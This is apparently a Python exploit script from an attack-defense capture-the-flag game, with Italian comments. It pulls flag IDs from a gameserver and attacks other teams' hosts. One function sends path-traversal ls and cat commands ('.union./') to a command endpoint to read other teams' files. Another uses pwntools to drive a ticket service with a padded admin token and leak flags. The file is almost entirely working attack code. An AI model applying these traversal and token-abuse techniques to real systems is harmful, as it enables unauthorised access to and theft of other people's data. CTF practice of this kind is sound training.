import requests
import json
from pwn import *

context.log_level = 'error'

# --- SISTEMA DI CACHE PER I FLAG_IDS ---
# Evita di fare 84 richieste al gameserver per ogni servizio!
_cached_flagids = {}
_cache_time = 0

def get_flagids():
    global _cached_flagids, _cache_time
    # Aggiorna la cache solo se sono passati più di 60 secondi
    if time.time() - _cache_time > 60 or not _cached_flagids:
        try:
            _cached_flagids = requests.get("http://10.10.0.1:8081/flagIds", timeout=5).json()
            _cache_time = time.time()
        except Exception as e:
            print(f"  [!] Impossibile scaricare flagIds dal Gameserver: {e}")
    return _cached_flagids

def exploit_serviceA(ip: str) -> list[str]:

    TICK = 73
    TEAM_ID = ip.split(".")[2]

    flagids = requests.get("http://10.10.0.1:8081/flagIds").json()

    user_id = flagids["CApp"][str(TEAM_ID)][str(TICK)]["user_id"]


    s = requests.Session()


    header = {
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate, zstd",
        "Connection": "keep-alive",
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "python-requests/2.31.0"
    }

    payload = {
        "username" : "lorenzo", 
        "password" : "lorenzo"
    }

    #s.post(ip+"/register", data = payload, headers = header)

    response = s.post("http://"+ip+"/login", data = payload, headers = header)

    # print(s.cookies)
    # print(s.cookies.get_dict()["session"])

    response = s.post("http://"+ip+"/command", data = "{\"command\": \"ls .union./.union./.union./opt/volumes/volume-"+user_id+"/*\"}", headers = {
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
        "Content-Type": "application/json",
    })

    print(response.text)


    file = response.text.replace(":", " ").replace("\"", "").replace("}", "").replace("{", "").split()[2]


    response = s.post("http://"+ip+"/command", data = "{\"command\": \"cat .union./.union./.union./opt/volumes/volume-"+user_id+"/" +file+"\"}", headers = {
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
        "Content-Type": "application/json",
    })

    result = response.text.split(":")[1].replace("\"","").replace("}", "")
    return [result]

def exploit_serviceB(ip: str) -> list[str]:
    return []

context.log_level = 'error'

def exploit_TiCCket(ip: str) -> list[str]:
    try:
        TEAM_ID = ip.split(".")[2]

        # Usiamo la memoria cache invece di intasare il server
        flagids_resp = get_flagids()
        if not flagids_resp:
            return []

        # Estrapoliamo il ctf_id
        team_data = flagids_resp.get("TiCCket", {}).get(str(TEAM_ID), {})
        if not team_data:
            return []

        latest_tick = max(map(int, team_data.keys()))
        ctf_id = team_data[str(latest_tick)]["ctf_id"]

        # Attacco vero e proprio
        io = remote(ip, 1337, timeout=3)
        io.sendlineafter(b"> ", b"1")
        io.sendlineafter(b"CTF ID: ", ctf_id.encode())
        io.sendlineafter(b"Admin token (leave empty for player): ", b"aaaaaaaaaaaaaaaaaaaaaaaaaaaa")
        io.sendlineafter(b"> ", b"3")
        io.sendlineafter(b"Index: ", b"0")
        io.sendlineafter(b"> ", b"2")
        io.recvuntil(b"Admin: Here's a hint: ")
        
        flag = io.recvline().decode().strip().split(" ")[-1]
        io.close()

        return [flag]

    except Exception as e:
        # ORA STAMPIAMO L'ERRORE! 
        # Se leggi "timeout", la macchina del team avversario è spenta (normale)
        # Se leggi KeyError o EOFError, l'exploit pwntools sta fallendo
        print(f"  [!] Errore su {ip}: {e}")
        return []

# Liste of tuples (service_name, exploit_function)
EXPLOITS = [
    ("TiCCket", exploit_TiCCket),
    # ("serviceA", exploit_serviceA), # Rimetti questo se ti serve ancora
]